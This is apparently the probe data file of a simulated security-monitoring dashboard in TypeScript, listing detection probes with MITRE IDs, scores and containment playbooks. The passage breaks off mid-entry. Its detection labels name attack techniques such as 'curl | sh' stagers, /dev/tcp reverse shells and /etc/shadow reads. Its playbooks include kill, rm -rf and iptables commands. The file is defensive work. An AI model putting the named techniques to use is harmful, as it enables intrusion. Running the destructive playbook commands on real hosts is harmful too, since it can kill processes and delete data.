import { Language } from './translations';
import { LogEvent, ShapFeature } from './simulationLogs';

export type ProbeDomain =
  | 'nlp_logs'
  | 'entropy_auth'
  | 'dl_malware'
  | 'lstm_chains'
  | 'soar_governance';

export type ProbeStatus =
  | 'ACTIVE THREAT'
  | 'AI CONTAINED'
  | 'ANOMALY WATCH'
  | 'NOMINAL';

export type ProbeSeverity = 'critical' | 'high' | 'medium' | 'low';

export type GovernanceTag = 'SOAR' | 'HITL';

export type AttackScenarioId = 'ssh_polymorphic' | 'dns_c2' | 'priv_esc';

export type HitlTier = 'hitl_mandatory' | 'soar_auto_eligible';

export interface HitlQueueItem {
  id: string;
  probeIds: string[];
  tier: HitlTier;
  severity: 'critical' | 'high';
  title: Record<Language, string>;
  riskReason: Record<Language, string>;
  target: string;
  command: string;
  timestamp: string;
  status: 'pending' | 'approved' | 'dismissed';
}

export interface SecurityProbe {
  id: string;
  domain: ProbeDomain;
  name: Record<Language, string>;
  target: string;
  score: number;
  status: ProbeStatus;
  severity: ProbeSeverity;
  governanceTag?: GovernanceTag;
  latencyMs: number;
  mitre: string;
  shapFeatures: ShapFeature[];
  reasoning: Record<Language, string>;
  playbook?: {
    command: string;
    targetIp: string;
    targetPid: string;
    targetBinary: string;
  };
}

export function getProbeSeverity(probe: SecurityProbe): ProbeSeverity {
  return probe.severity;
}

export const INITIAL_PROBES: SecurityProbe[] = [
  // 1. Log Parsing & NLP Signals (7 probes: PRB-01 to PRB-07)
  {
    id: 'PRB-01',
    domain: 'nlp_logs',
    name: {
      fr: 'Dérive de Gabarit Syslog (Drain3)',
      en: 'Syslog Template Drift (Drain3)',
      ar: 'انحراف قوالب سجلات Syslog',
    },
    target: '/var/log/syslog',
    score: 0.14,
    status: 'NOMINAL',
    severity: 'low',
    latencyMs: 1.1,
    mitre: 'T1070',
    shapFeatures: [
      { feature: 'drain3_template_match', value: '99.6%', weight: 0.03 },
      { feature: 'rfc5424_schema_ok', value: 'valid', weight: 0.01 },
    ],
    reasoning: {
      fr: 'Gabarits syntaxiques Drain3 stables sur l’ensemble des journaux système.',
      en: 'Drain3 NLP log templates remain consistent across host syslog streams.',
      ar: 'قوالب التحليل اللغوي Drain3 مستقرة عبر جميع سجلات النظام.',
    },
  },
  {
    id: 'PRB-02',
    domain: 'nlp_logs',
    name: {
      fr: 'Garde d’Injection de Délimiteurs Log',
      en: 'Log Delimiter Injection Guard',
      ar: 'حماية حقن فواصل السجلات',
    },
    target: 'rsyslog:parser',
    score: 0.19,
    status: 'AI CONTAINED',
    severity: 'high',
    governanceTag: 'SOAR',
    latencyMs: 1.8,
    mitre: 'T1070.002',
    shapFeatures: [
      { feature: 'crlf_escape_stripped', value: 'blocked', weight: 0.08 },
      { feature: 'utf8_sanitized', value: 'enforced', weight: 0.04 },
    ],
    reasoning: {
      fr: 'Tentative d’injection CRLF dans un message syslog neutralisée par SOAR.',
      en: 'Syslog CRLF delimiter spoofing attempt stripped automatically by SOAR parser.',
      ar: 'تم تحييد محاولة حقن فواصل CRLF في السجلات تلقائياً عبر SOAR.',
    },
  },
  {
    id: 'PRB-03',
    domain: 'nlp_logs',
    name: {
      fr: 'Anomalie NLP Arguments Sudo',
      en: 'Sudo Command NLP Anomaly',
      ar: 'شذوذ لغوي في أوامر Sudo',
    },
    target: 'auditd:sudo-argv',
    score: 0.66,
    status: 'ANOMALY WATCH',
    severity: 'high',
    latencyMs: 3.4,
    mitre: 'T1548.003',
    shapFeatures: [
      { feature: 'base64_cli_token_entropy', value: '4.91 bits', weight: 0.29 },
      { feature: 'unusual_sudo_flag', value: '-n / -S', weight: 0.19 },
    ],
    reasoning: {
      fr: 'Présence d’arguments encodés inhabituels détectée par analyse lexicale NLP.',
      en: 'Unusual encoded command-line tokens flagged by NLP argument tokenizer.',
      ar: 'رصد معاملات أوامر مشفرة غير معتادة عبر المحلل اللغوي NLP.',
    },
  },
  {
    id: 'PRB-04',
    domain: 'nlp_logs',
    name: {
      fr: 'Entropie Lexicale Sous-Domaines DNS',
      en: 'DNS Subdomain Lexical Entropy',
      ar: 'إنتروبيا نصية لنطاقات DNS الفرعية',
    },
    target: 'coredns-01:53',
    score: 0.69,
    status: 'ANOMALY WATCH',
    severity: 'high',
    latencyMs: 4.2,
    mitre: 'T1071.004',
    shapFeatures: [
      { feature: 'dns_ngram_entropy', value: '4.48 bits', weight: 0.32 },
      { feature: 'txt_payload_len', value: '218 B', weight: 0.21 },
    ],
    reasoning: {
      fr: 'Entropie lexicale élevée dans les requêtes TXT suggérant un tunnel DNS.',
      en: 'Elevated character n-gram entropy in TXT queries indicative of DNS tunneling.',
      ar: 'ارتفاع الإنتروبيا النصية في استعلامات TXT مما يشير إلى نفق DNS.',
    },
  },
  {
    id: 'PRB-05',
    domain: 'nlp_logs',
    name: {
      fr: 'Empreinte Client & Bannière SSH',
      en: 'SSH Client Banner Fingerprint',
      ar: 'بصمة عميل وبنود SSH',
    },
    target: 'prod-ai-01:22',
    score: 0.12,
    status: 'NOMINAL',
    severity: 'low',
    latencyMs: 1.5,
    mitre: 'T1021.004',
    shapFeatures: [
      { feature: 'openssh_banner_known', value: 'OpenSSH_9.6', weight: 0.02 },
    ],
    reasoning: {
      fr: 'Bannières clientes conformes aux clients OpenSSH autorisés.',
      en: 'Client protocol banners match authorized OpenSSH workstation signatures.',
      ar: 'توقيعات بروتوكول العميل مطابقة لإصدارات OpenSSH المصرح بها.',
    },
  },
  {
    id: 'PRB-06',
    domain: 'nlp_logs',
    name: {
      fr: 'Garde Prompt Injection (Assistant Log)',
      en: 'Prompt Injection Guard (Log Text)',
      ar: 'حماية حقن الأوامر النصية (LLM)',
    },
    target: 'xai-summarizer:nlp',
    score: 0.21,
    status: 'AI CONTAINED',
    severity: 'high',
    governanceTag: 'HITL',
    latencyMs: 5.2,
    mitre: 'AML.T0051',
    shapFeatures: [
      { feature: 'instruction_override_token', value: 'quarantined', weight: 0.11 },
      { feature: 'telemetry_isolation_gate', value: 'enforced', weight: 0.04 },
    ],
    reasoning: {
      fr: 'Chaîne d’injection de prompt isolée hors des vecteurs numériques sous revue HITL.',
      en: 'Textual prompt-injection attempt quarantined away from numeric telemetry under HITL.',
      ar: 'تم عزل محاولة حقن أوامر نصية بعيداً عن القياسات الرقمية تحت إشراف HITL.',
    },
  },
  {
    id: 'PRB-07',
    domain: 'nlp_logs',
    name: {
      fr: 'Anomalie Tokens EXECVE (curl | sh)',
      en: 'EXECVE Shell Token Anomaly (curl | sh)',
      ar: 'شذوذ رموز EXECVE (curl | sh)',
    },
    target: 'pts/2:pid-48204',
    score: 0.88,
    status: 'ACTIVE THREAT',
    severity: 'critical',
    governanceTag: 'SOAR',
    latencyMs: 2.9,
    mitre: 'T1059.004',
    shapFeatures: [
      { feature: 'curl_untrusted_ip_url', value: '194.169.175.88', weight: 0.36 },
      { feature: 'exec_from_tmp_hidden', value: '/tmp/.sysd/', weight: 0.31 },
    ],
    reasoning: {
      fr: 'Chaîne EXECVE critique téléchargeant un stager externe dans /tmp/.sysd.',
      en: 'Critical EXECVE token sequence fetching untrusted shell stager into /tmp/.sysd.',
      ar: 'تسلسل أوامر EXECVE حرج يحمّل أداة غير موثوقة داخل المجلد المخفي /tmp/.sysd.',
    },
    playbook: {
      command: 'kill -9 48204 && rm -rf /tmp/.sysd',
      targetIp: '194.169.175.88',
      targetPid: '48204',
      targetBinary: '/usr/bin/curl',
    },
  },

  // 2. Temporal Entropy & Auth Anomalies (7 probes: PRB-08 to PRB-14)
  {
    id: 'PRB-08',
    domain: 'entropy_auth',
    name: {
      fr: 'Force Brute SSH Root (Rafale)',
      en: 'SSH Root Brute-Force Burst',
      ar: 'اندفاع القوة الغاشمة SSH Root',
    },
    target: 'prod-ai-01:22',
    score: 0.94,
    status: 'ACTIVE THREAT',
    severity: 'critical',
    governanceTag: 'HITL',
    latencyMs: 2.8,
    mitre: 'T1110.001',
    shapFeatures: [
      { feature: 'ssh_fail_velocity_30s', value: '42 req/s', weight: 0.38 },
      { feature: 'target_privileged_uid0', value: 'root', weight: 0.27 },
      { feature: 'geo_asn_reputation', value: '185.220.101.47', weight: 0.19 },
    ],
    reasoning: {
      fr: 'Rafale d’authentifications root depuis une IP externe suspecte.',
      en: 'High-velocity root authentication spray originating from external exit IP.',
      ar: 'هجوم متسارع لمحاولات مصادقة root من عنوان IP خارجي مشبوه.',
    },
    playbook: {
      command: 'iptables -I INPUT -s 185.220.101.47 -j DROP',
      targetIp: '185.220.101.47',
      targetPid: '48129',
      targetBinary: '/usr/sbin/sshd',
    },
  },
  {
    id: 'PRB-09',
    domain: 'entropy_auth',
    name: {
      fr: 'Entropie Temporelle Inter-Arrivées',
      en: 'Inter-Arrival Temporal Entropy',
      ar: 'إنتروبيا التوقيت الزمني للمحاولات',
    },
    target: 'sshd:timing-window',
    score: 0.87,
    status: 'ACTIVE THREAT',
    severity: 'high',
    governanceTag: 'SOAR',
    latencyMs: 2.4,
    mitre: 'T1110',
    shapFeatures: [
      { feature: 'temporal_entropy_dt', value: '0.08 bits (bot)', weight: 0.41 },
      { feature: 'jitter_variance_ms', value: '1.2 ms', weight: 0.26 },
    ],
    reasoning: {
      fr: 'Entropie temporelle quasi nulle confirmant un automate scripté plutôt qu’un opérateur.',
      en: 'Near-zero inter-arrival entropy confirms scripted automation rather than human typing.',
      ar: 'انخفاض حاد في الإنتروبيا الزمنية يؤكد هجوماً آلياً مبرمجاً وليس خطأً بشرياً.',
    },
    playbook: {
      command: 'iptables -I INPUT -s 185.220.101.47 -j DROP',
      targetIp: '185.220.101.47',
      targetPid: '48129',
      targetBinary: '/usr/sbin/sshd',
    },
  },
  {
    id: 'PRB-10',
    domain: 'entropy_auth',
    name: {
      fr: 'Connexion Admin Suspecte (svc_ml)',
      en: 'Unusual Admin Login (svc_ml)',
      ar: 'تسجيل دخول إداري غير معتاد (svc_ml)',
    },
    target: 'svc_ml@pts/2',
    score: 0.91,
    status: 'ACTIVE THREAT',
    severity: 'critical',
    governanceTag: 'HITL',
    latencyMs: 3.1,
    mitre: 'T1078',
    shapFeatures: [
      { feature: 'post_bruteforce_success', value: 'svc_ml', weight: 0.39 },
      { feature: 'auth_method_downgrade', value: 'password', weight: 0.28 },
    ],
    reasoning: {
      fr: 'Connexion par mot de passe réussie juste après la rafale SSH : validation HITL requise.',
      en: 'Password login succeeded immediately post-spray; escalated to HITL approval gate.',
      ar: 'نجاح دخول بكلمة مرور مباشرة بعد موجة الفشل: مُحال لبوابة الموافقة HITL.',
    },
    playbook: {
      command: 'iptables -I INPUT -s 185.220.101.47 -j DROP && usermod -L svc_ml',
      targetIp: '185.220.101.47',
      targetPid: '48195',
      targetBinary: 'sshd: svc_ml@pts/2',
    },
  },
  {
    id: 'PRB-11',
    domain: 'entropy_auth',
    name: {
      fr: 'Bourrage d’Identifiants Distribué',
      en: 'Distributed Credential Stuffing',
      ar: 'حشو بيانات الاعتماد الموزع',
    },
    target: 'gateway-02:443/login',
    score: 0.58,
    status: 'ANOMALY WATCH',
    severity: 'medium',
    latencyMs: 3.6,
    mitre: 'T1110.004',
    shapFeatures: [
      { feature: 'distinct_user_ratio', value: '0.94', weight: 0.26 },
      { feature: 'ja4_tls_fingerprint', value: 'python-httpx', weight: 0.18 },
    ],
    reasoning: {
      fr: 'Diversité élevée de comptes ciblés avec empreinte TLS automatisée.',
      en: 'High distinct-username spread paired with automated HTTP client TLS signature.',
      ar: 'تنوع مرتفع لأسماء الحسابات مقترن ببصمة عميل HTTP آلي.',
    },
  },
  {
    id: 'PRB-12',
    domain: 'entropy_auth',
    name: {
      fr: 'Protection Clés SSH (authorized_keys)',
      en: 'SSH Key Injection Guard',
      ar: 'حماية حقن مفاتيح SSH',
    },
    target: '~/.ssh/authorized_keys',
    score: 0.22,
    status: 'AI CONTAINED',
    severity: 'high',
    governanceTag: 'SOAR',
    latencyMs: 2.2,
    mitre: 'T1098.004',
    shapFeatures: [
      { feature: 'authorized_keys_write', value: 'blocked', weight: 0.09 },
      { feature: 'immutable_flag', value: '+i enforced', weight: 0.04 },
    ],
    reasoning: {
      fr: 'Ajout non autorisé de clé publique bloqué par verrouillage SOAR.',
      en: 'Unauthorized public key append blocked automatically by SOAR immutable lock.',
      ar: 'تم إحباط إضافة مفتاح SSH غير مصرح به عبر قفل SOAR التلقائي.',
    },
  },
  {
    id: 'PRB-13',
    domain: 'entropy_auth',
    name: {
      fr: 'Intégrité Pile PAM Auth',
      en: 'PAM Auth Stack Integrity',
      ar: 'سلامة حزمة مصادقة PAM',
    },
    target: 'prod-ai-01:/etc/pam.d',
    score: 0.11,
    status: 'NOMINAL',
    severity: 'low',
    latencyMs: 1.9,
    mitre: 'T1556.003',
    shapFeatures: [
      { feature: 'pam_module_hash_ok', value: 'verified', weight: 0.02 },
    ],
    reasoning: {
      fr: 'Modules PAM conformes sans modification non autorisée.',
      en: 'PAM configuration checksums verified with zero tampering.',
      ar: 'تواقيع وحدات PAM سليمة دون أي تعديل غير مصرح به.',
    },
  },
  {
    id: 'PRB-14',
    domain: 'entropy_auth',
    name: {
      fr: 'Vérification Rejeu de Jeton JWT',
      en: 'JWT Session Replay Check',
      ar: 'فحص إعادة استخدام رموز JWT',
    },
    target: 'iam-proxy-01:8443',
    score: 0.09,
    status: 'NOMINAL',
    severity: 'low',
    latencyMs: 1.6,
    mitre: 'T1528',
    shapFeatures: [
      { feature: 'jwt_nonce_uniqueness', value: '100%', weight: 0.02 },
    ],
    reasoning: {
      fr: 'Aucune réutilisation suspecte de jeton détectée entre IP distinctes.',
      en: 'Zero replayed session tokens observed across diverging source IPs.',
      ar: 'لم يُرصد أي إعادة استخدام لرموز الجلسات عبر عناوين IP متباينة.',
    },
  },

  // 3. Deep Learning & Polymorphic Malware Behavior (7 probes: PRB-15 to PRB-21)
  {
    id: 'PRB-15',
    domain: 'dl_malware',
    name: {
      fr: 'Charge Polymorphe Zero-Day (Autoencoder)',
      en: 'Polymorphic Zero-Day ELF (Autoencoder)',
      ar: 'حمولة متعددة الأشكال (Autoencoder)',
    },
    target: '/tmp/.sysd/poly_agent',
    score: 0.96,
    status: 'ACTIVE THREAT',
    severity: 'critical',
    governanceTag: 'HITL',
    latencyMs: 6.4,
    mitre: 'T1027',
    shapFeatures: [
      { feature: 'polymorphic_elf_entropy', value: '7.84 bits/B', weight: 0.43 },
      { feature: 'exec_from_tmp_hidden', value: '/tmp/.sysd/', weight: 0.31 },
      { feature: 'autoencoder_mse_zscore', value: '4.18σ', weight: 0.21 },
    ],
    reasoning: {
      fr: 'Écart de reconstruction Autoencoder majeur sur binaire obfusqué sans signature.',
      en: 'Severe Autoencoder reconstruction spike on zero-signature obfuscated ELF binary.',
      ar: 'ارتفاع حاد في خطأ إعادة البناء Autoencoder لملف تنفيذي مموّه دون توقيع مسبق.',
    },
    playbook: {
      command: 'kill -9 48219 && rm -rf /tmp/.sysd',
      targetIp: '194.169.175.88',
      targetPid: '48219',
      targetBinary: '/tmp/.sysd/poly_agent',
    },
  },
  {
    id: 'PRB-16',
    domain: 'dl_malware',
    name: {
      fr: 'Masquage de Processus (comm=kworker)',
      en: 'Process Masquerading (kworker Spoof)',
      ar: 'تمويه اسم العملية (kworker)',
    },
    target: 'pid-48219:comm=kworker',
    score: 0.93,
    status: 'ACTIVE THREAT',
    severity: 'critical',
    governanceTag: 'HITL',
    latencyMs: 5.8,
    mitre: 'T1036.005',
    shapFeatures: [
      { feature: 'argv0_comm_mismatch', value: 'poly_agent!=kworker', weight: 0.41 },
      { feature: 'syscall_entropy_shift', value: '3.92σ', weight: 0.29 },
    ],
    reasoning: {
      fr: 'Processus usurpant un nom noyau kworker alors que le binaire ELF provient de /tmp.',
      en: 'User-space binary spoofing kernel thread name kworker from hidden /tmp path.',
      ar: 'عملية تنتحل اسم النواة kworker بينما مصدرها الفعلي مجلد مخفي في /tmp.',
    },
    playbook: {
      command: 'kill -9 48219 && rm -f /tmp/.sysd/poly_agent',
      targetIp: '185.220.101.47',
      targetPid: '48219',
      targetBinary: '/tmp/.sysd/poly_agent',
    },
  },
  {
    id: 'PRB-17',
    domain: 'dl_malware',
    name: {
      fr: 'Dérive Syscall Zero-Day (eBPF)',
      en: 'Zero-Day Syscall Distribution Shift',
      ar: 'انحراف نداءات النظام Zero-Day',
    },
    target: 'eBPF:syscall-vector',
    score: 0.71,
    status: 'ANOMALY WATCH',
    severity: 'high',
    latencyMs: 4.9,
    mitre: 'T1055',
    shapFeatures: [
      { feature: 'unseen_syscall_ngram', value: 'mprotect+exec', weight: 0.31 },
      { feature: 'isolation_forest_score', value: '-0.68', weight: 0.22 },
    ],
    reasoning: {
      fr: 'Séquence d’appels noyau proche du seuil d’anomalie surveillée par Isolation Forest.',
      en: 'Kernel syscall profile approaching threshold τ flagged by Isolation Forest.',
      ar: 'نمط نداءات النظام يقترب من العتبة الحرجة تحت مراقبة Isolation Forest.',
    },
  },
  {
    id: 'PRB-18',
    domain: 'dl_malware',
    name: {
      fr: 'Exécution Sans Fichier (memfd_create)',
      en: 'Fileless Execution (memfd_create)',
      ar: 'تنفيذ في الذاكرة دون ملف (memfd)',
    },
    target: 'kernel:memfd_anon',
    score: 0.24,
    status: 'AI CONTAINED',
    severity: 'critical',
    governanceTag: 'SOAR',
    latencyMs: 3.9,
    mitre: 'T1620',
    shapFeatures: [
      { feature: 'memfd_execve_blocked', value: 'SIGKILL', weight: 0.12 },
    ],
    reasoning: {
      fr: 'Exécution anonyme en mémoire bloquée automatiquement par politique eBPF + SOAR.',
      en: 'In-memory anonymous ELF execution blocked automatically via eBPF + SOAR rule.',
      ar: 'تم منع تنفيذ حمولة في الذاكرة عبر وحدة eBPF وسياسة SOAR.',
    },
  },
  {
    id: 'PRB-19',
    domain: 'dl_malware',
    name: {
      fr: 'Détournement LD_PRELOAD',
      en: 'LD_PRELOAD Library Hijack',
      ar: 'اختطاف المكتبات LD_PRELOAD',
    },
    target: '/etc/ld.so.preload',
    score: 0.08,
    status: 'NOMINAL',
    severity: 'low',
    latencyMs: 1.8,
    mitre: 'T1574.006',
    shapFeatures: [
      { feature: 'ld_preload_env_count', value: '0', weight: 0.02 },
    ],
    reasoning: {
      fr: 'Aucune bibliothèque partagée suspecte préchargée dans l’espace utilisateur.',
      en: 'Zero unauthorized shared library preloading observed across processes.',
      ar: 'لا توجد أي مكتبات محقونة عبر LD_PRELOAD في فضاء المستخدم.',
    },
  },
  {
    id: 'PRB-20',
    domain: 'dl_malware',
    name: {
      fr: 'Garde Module Noyau Non Signé (LKM)',
      en: 'Unsigned Kernel Module Guard',
      ar: 'مراقبة وحدات النواة غير الموقعة',
    },
    target: 'kernel:sys_init_module',
    score: 0.07,
    status: 'NOMINAL',
    severity: 'low',
    latencyMs: 2.3,
    mitre: 'T1014',
    shapFeatures: [
      { feature: 'module_sig_enforced', value: 'true', weight: 0.01 },
    ],
    reasoning: {
      fr: 'Signature stricte des modules noyau vérifiée sans anomalie.',
      en: 'Kernel module signature enforcement intact; zero unsigned LKM loads.',
      ar: 'التحقق من تواقيع وحدات النواة سليم دون أي تحميل مشبوه.',
    },
  },
  {
    id: 'PRB-21',
    domain: 'dl_malware',
    name: {
      fr: 'Intégrité Binaire IMA SHA-256',
      en: 'IMA Binary Checksum Baseline',
      ar: 'سلامة بصمات الملفات IMA',
    },
    target: '/usr/sbin/sshd',
    score: 0.05,
    status: 'NOMINAL',
    severity: 'low',
    latencyMs: 3.1,
    mitre: 'T1554',
    shapFeatures: [
      { feature: 'ima_sha256_match', value: '100%', weight: 0.01 },
    ],
    reasoning: {
      fr: 'Empreintes des binaires critiques conformes au manifeste de référence.',
      en: 'System binary SHA-256 digests match golden IMA integrity baseline.',
      ar: 'بصمات SHA-256 للملفات النظامية مطابقة تماماً للمرجع الموثوق.',
    },
  },

  // 4. Sequential Attack Chains (LSTM) (7 probes: PRB-22 to PRB-28)
  {
    id: 'PRB-22',
    domain: 'lstm_chains',
    name: {
      fr: 'Chaîne SSH → Auth → Dépôt /tmp (LSTM)',
      en: 'SSH → Auth → /tmp Drop Chain (LSTM)',
      ar: 'سلسلة اختراق SSH ثم زرع /tmp',
    },
    target: 'lstm-seq:killchain-01',
    score: 0.92,
    status: 'ACTIVE THREAT',
    severity: 'critical',
    governanceTag: 'HITL',
    latencyMs: 8.6,
    mitre: 'T1105',
    shapFeatures: [
      { feature: 'lstm_stage_transition', value: '3/3 matched', weight: 0.42 },
      { feature: 'parent_session_bruteforced', value: 'svc_ml', weight: 0.27 },
    ],
    reasoning: {
      fr: 'LSTM relie la rafale SSH, la connexion svc_ml et le téléchargement dans /tmp.',
      en: 'LSTM links brute-force burst, svc_ml login, and /tmp payload staging into one chain.',
      ar: 'يربط نموذج LSTM موجة SSH ودخول svc_ml وتحميل الحمولة في سلسلة واحدة.',
    },
    playbook: {
      command: 'usermod -L svc_ml && kill -9 48204 48219 && rm -rf /tmp/.sysd',
      targetIp: '185.220.101.47',
      targetPid: '48219',
      targetBinary: '/tmp/.sysd/poly_agent',
    },
  },
  {
    id: 'PRB-23',
    domain: 'lstm_chains',
    name: {
      fr: 'Balise C2 Chiffrée Sortante (:8443)',
      en: 'Encrypted Outbound C2 Beacon (:8443)',
      ar: 'اتصال تحكم دوري مشفر C2 (:8443)',
    },
    target: 'egress:194.169.175.88:8443',
    score: 0.95,
    status: 'ACTIVE THREAT',
    severity: 'critical',
    governanceTag: 'HITL',
    latencyMs: 7.9,
    mitre: 'T1071.001',
    shapFeatures: [
      { feature: 'outbound_c2_tls_beacon', value: ':8443', weight: 0.44 },
      { feature: 'c2_beacon_periodicity', value: '30.0s ±0.02', weight: 0.31 },
    ],
    reasoning: {
      fr: 'Flux sortant périodique chiffré corrélé au binaire polymorphe par LSTM.',
      en: 'Periodic encrypted egress beacon correlated with polymorphic binary via LSTM.',
      ar: 'اتصال تحكم دوري مشفر مرتبط بالملف متعدد الأشكال عبر نموذج LSTM.',
    },
    playbook: {
      command: 'iptables -I OUTPUT -d 194.169.175.88 -p tcp --dport 8443 -j DROP',
      targetIp: '194.169.175.88',
      targetPid: '48219',
      targetBinary: '/tmp/.sysd/poly_agent',
    },
  },
  {
    id: 'PRB-24',
    domain: 'lstm_chains',
    name: {
      fr: 'Séquence Sudo → Lecture /etc/shadow',
      en: 'Sudo → /etc/shadow Probe Chain',
      ar: 'تسلسل Sudo لقراءة /etc/shadow',
    },
    target: 'auditd:uid=1004',
    score: 0.67,
    status: 'ANOMALY WATCH',
    severity: 'high',
    latencyMs: 4.5,
    mitre: 'T1003.008',
    shapFeatures: [
      { feature: 'shadow_open_eperm', value: 'EACCES', weight: 0.31 },
      { feature: 'non_root_uid_probe', value: 'uid=1004', weight: 0.22 },
    ],
    reasoning: {
      fr: 'Énumération sudo suivie d’une tentative de lecture de /etc/shadow bloquée par DAC.',
      en: 'Sudo enumeration followed by denied non-root read attempt against /etc/shadow.',
      ar: 'استعلام sudo متبوع بمحاولة قراءة غير مصرح بها لملف /etc/shadow.',
    },
  },
  {
    id: 'PRB-25',
    domain: 'lstm_chains',
    name: {
      fr: 'Chaîne Shell Inverse (/dev/tcp)',
      en: 'Reverse Shell (/dev/tcp) Lineage',
      ar: 'تسلسل الصدفة العكسية /dev/tcp',
    },
    target: 'bash:fd-redirect',
    score: 0.23,
    status: 'AI CONTAINED',
    severity: 'high',
    governanceTag: 'SOAR',
    latencyMs: 4.1,
    mitre: 'T1059.004',
    shapFeatures: [
      { feature: 'bash_dev_tcp_fd', value: 'terminated', weight: 0.11 },
    ],
    reasoning: {
      fr: 'Redirection interactive vers socket distant interrompue instantanément par eBPF.',
      en: 'Interactive bash socket redirection severed automatically by eBPF LSM.',
      ar: 'تم قطع اتصال الصدفة العكسية عبر /dev/tcp تلقائياً بواسطة eBPF.',
    },
  },
  {
    id: 'PRB-26',
    domain: 'lstm_chains',
    name: {
      fr: 'Séquence SSRF Métadonnées Cloud',
      en: 'Cloud Metadata SSRF Sequence',
      ar: 'سلسلة SSRF لبيانات السحابة',
    },
    target: 'api-pod:169.254.169.254',
    score: 0.25,
    status: 'AI CONTAINED',
    severity: 'high',
    governanceTag: 'SOAR',
    latencyMs: 3.3,
    mitre: 'T1552.005',
    shapFeatures: [
      { feature: 'imds_v2_hop_limit', value: 'blocked', weight: 0.10 },
    ],
    reasoning: {
      fr: 'Requête SSRF vers 169.254.169.254 bloquée par stratégie réseau SOAR.',
      en: 'Outbound SSRF chain targeting 169.254.169.254 dropped by SOAR policy.',
      ar: 'تم إسقاط محاولة SSRF نحو 169.254.169.254 عبر سياسة الشبكة SOAR.',
    },
  },
  {
    id: 'PRB-27',
    domain: 'lstm_chains',
    name: {
      fr: 'Séquence Balayage Latéral SMB',
      en: 'Lateral SMB Fanout Sequence',
      ar: 'تسلسل المسح الجانبي SMB',
    },
    target: 'subnet-10.24:445',
    score: 0.11,
    status: 'NOMINAL',
    severity: 'low',
    latencyMs: 2.1,
    mitre: 'T1021.002',
    shapFeatures: [
      { feature: 'port_445_fanout', value: '0 hosts', weight: 0.02 },
    ],
    reasoning: {
      fr: 'Aucune séquence de propagation latérale observée sur le port TCP/445.',
      en: 'No horizontal lateral movement sequences detected across port 445.',
      ar: 'لا توجد أي محاولات انتشار جانبي عبر المنفذ TCP/445.',
    },
  },
  {
    id: 'PRB-28',
    domain: 'lstm_chains',
    name: {
      fr: 'Vérification Persistance Cron',
      en: 'Cron Persistence Chain Check',
      ar: 'فحص ترسيخ البقاء عبر Cron',
    },
    target: '/etc/cron.d/sysupd',
    score: 0.13,
    status: 'NOMINAL',
    severity: 'low',
    latencyMs: 1.9,
    mitre: 'T1053.003',
    shapFeatures: [
      { feature: 'crontab_mtime_drift', value: '0 changes', weight: 0.02 },
    ],
    reasoning: {
      fr: 'Aucune tâche planifiée non autorisée détectée hors maintenance signée.',
      en: 'No unauthorized crontab persistence entries outside signed windows.',
      ar: 'لم تُسجل أي مهام Cron مشبوهة خارج نوافذ الصيانة الموثقة.',
    },
  },

  // 5. SOAR Containment, HITL Gates & AI Integrity/Privacy (7 probes: PRB-29 to PRB-35)
  {
    id: 'PRB-29',
    domain: 'soar_governance',
    name: {
      fr: 'Porte HITL Isolation Serveur Critique',
      en: 'HITL Critical Server Isolation Gate',
      ar: 'بوابة HITL لعزل الخادم الحرج',
    },
    target: 'prod-ai-tissemsilt-01',
    score: 0.74,
    status: 'ANOMALY WATCH',
    severity: 'critical',
    governanceTag: 'HITL',
    latencyMs: 2.5,
    mitre: 'M1037',
    shapFeatures: [
      { feature: 'blast_radius_tier3', value: 'core_host', weight: 0.35 },
      { feature: 'hitl_operator_approval', value: 'awaiting', weight: 0.25 },
    ],
    reasoning: {
      fr: 'Isolation du nœud critique préparée par SOAR et maintenue en attente d’accord HITL.',
      en: 'Core host isolation playbook staged by SOAR and held at mandatory HITL gate.',
      ar: 'إجراء عزل الخادم الحرج جاهز عبر SOAR وموقوف بانتظار موافقة HITL.',
    },
  },
  {
    id: 'PRB-30',
    domain: 'soar_governance',
    name: {
      fr: 'Application Pare-Feu Noyau SOAR',
      en: 'SOAR Kernel Firewall Enforcement',
      ar: 'تنفيذ الجدار الناري SOAR',
    },
    target: 'iptables:INPUT/OUTPUT',
    score: 0.16,
    status: 'AI CONTAINED',
    severity: 'high',
    governanceTag: 'SOAR',
    latencyMs: 1.4,
    mitre: 'M1037',
    shapFeatures: [
      { feature: 'iptables_rule_synced', value: 'enforced', weight: 0.05 },
    ],
    reasoning: {
      fr: 'Règles de filtrage automatisées SOAR actives et vérifiées sans collision.',
      en: 'Automated SOAR perimeter rules active and synchronized across host tables.',
      ar: 'قواعد الجدار الناري المؤتمتة عبر SOAR نشطة ومؤكدة دون تعارض.',
    },
  },
  {
    id: 'PRB-31',
    domain: 'soar_governance',
    name: {
      fr: 'Garde Empoisonnement (Signature HMAC)',
      en: 'Data Poisoning Guard (HMAC Log Sig)',
      ar: 'حماية تسميم البيانات (توقيع HMAC)',
    },
    target: 'kafka:auth-topic',
    score: 0.20,
    status: 'AI CONTAINED',
    severity: 'high',
    governanceTag: 'SOAR',
    latencyMs: 4.8,
    mitre: 'AML.T0020',
    shapFeatures: [
      { feature: 'hmac_log_sig_invalid', value: 'quarantined', weight: 0.12 },
    ],
    reasoning: {
      fr: 'Lot de télémétrie non signé isolé avant la phase de calibration nominale.',
      en: 'Unsigned telemetry batch quarantined before baseline training ingestion.',
      ar: 'تم عزل حزمة سجلات غير موقعة قبل دخولها بيانات الأساس التدريبية.',
    },
  },
  {
    id: 'PRB-32',
    domain: 'soar_governance',
    name: {
      fr: 'Sonde d’Évasion Adversariale (Seuil τ)',
      en: 'Adversarial Evasion Boundary Probe',
      ar: 'اختبار التهرب العدائي عند العتبة τ',
    },
    target: 'aegis-ae:τ=0.720',
    score: 0.65,
    status: 'ANOMALY WATCH',
    severity: 'high',
    governanceTag: 'HITL',
    latencyMs: 6.7,
    mitre: 'AML.T0015',
    shapFeatures: [
      { feature: 'boundary_probing_pattern', value: '0.68-0.71', weight: 0.29 },
      { feature: 'l2_perturbation_norm', value: '2.14', weight: 0.21 },
    ],
    reasoning: {
      fr: 'Sondes calibrées juste sous le seuil τ signalées pour revue HITL.',
      en: 'Boundary-probing telemetry calibrated just below τ=0.720 flagged for HITL.',
      ar: 'رصد محاولات تحايل مضبوطة أسفل العتبة τ=0.720 للمراجعة البشرية HITL.',
    },
  },
  {
    id: 'PRB-33',
    domain: 'soar_governance',
    name: {
      fr: 'Contrôle Dérive Modèle (PSI)',
      en: 'Model Distribution Drift (PSI)',
      ar: 'مراقبة انحراف التوزيع (PSI)',
    },
    target: 'psi-monitor:0.18',
    score: 0.18,
    status: 'NOMINAL',
    severity: 'low',
    governanceTag: 'SOAR',
